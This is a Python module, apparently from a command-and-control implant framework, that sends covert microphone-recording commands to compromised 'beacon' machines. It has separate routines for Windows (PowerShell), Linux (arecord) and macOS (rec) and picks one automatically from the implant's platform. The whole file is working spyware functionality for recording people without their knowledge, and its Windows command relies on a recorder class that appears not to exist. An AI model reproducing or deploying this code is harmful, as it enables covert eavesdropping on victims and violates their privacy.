"""
Microphone Capture — Record audio from microphone
"""

import time
from typing import Dict, Any, Optional

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class MicrophoneCapture:
    """
    Microphone capture module
    
    Methods:
    - Windows: PowerShell, nircmd
    - Linux: arecord, ffmpeg
    - macOS: rec, ffmpeg
    """
    
    @staticmethod
    def capture_windows(implant_id: str, duration: int = 5) -> Optional[int]:
        """
        Record microphone on Windows
        
        Args:
            implant_id: Beacon ID
            duration: Duration in seconds
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "$r = New-Object System.Media.SoundRecorder; $r.RecordFor({duration}); $r.Save(\'audio.wav\')"'
        )
    
    @staticmethod
    def capture_linux(implant_id: str, duration: int = 5) -> Optional[int]:
        """
        Record microphone on Linux
        
        Args:
            implant_id: Beacon ID
            duration: Duration in seconds
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f"arecord -d {duration} -f cd -t wav audio.wav"
        )
    
    @staticmethod
    def capture_macos(implant_id: str, duration: int = 5) -> Optional[int]:
        """
        Record microphone on macOS
        
        Args:
            implant_id: Beacon ID
            duration: Duration in seconds
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f"rec -d {duration} audio.wav"
        )
    
    @staticmethod
    def capture(implant_id: str, duration: int = 5) -> Optional[int]:
        """
        Auto-detect platform and record microphone
        
        Args:
            implant_id: Beacon ID
            duration: Duration in seconds
            
        Returns:
            Task ID or None
        """
        implant = manager.get(implant_id)
        if not implant:
            return None
        
        platform = implant.get("platform", "windows").lower()
        
        if platform == "windows":
            return MicrophoneCapture.capture_windows(implant_id, duration)
        elif platform == "linux":
            return MicrophoneCapture.capture_linux(implant_id, duration)
        elif platform == "macos":
            return MicrophoneCapture.capture_macos(implant_id, duration)
        else:
            return None
